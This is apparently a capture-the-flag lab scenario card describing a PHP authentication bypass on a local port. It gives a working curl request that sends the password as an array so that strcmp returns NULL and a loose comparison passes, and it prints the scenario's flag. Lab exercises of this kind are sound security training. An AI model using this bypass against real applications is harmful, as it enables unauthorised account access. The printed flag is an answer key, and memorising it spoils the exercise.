# Scenario 055 — Auth bypass via password parameter array

**Port:** 8055 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** AUTH-TYPE-JUGGLING

`curl 'http://localhost:8055/?u=admin&p[]=anything'` → strcmp returns NULL, NULL==0 is true.

## Flag
`FLAG{bb0a6e6bbcb907381f0168868ff643e1}`
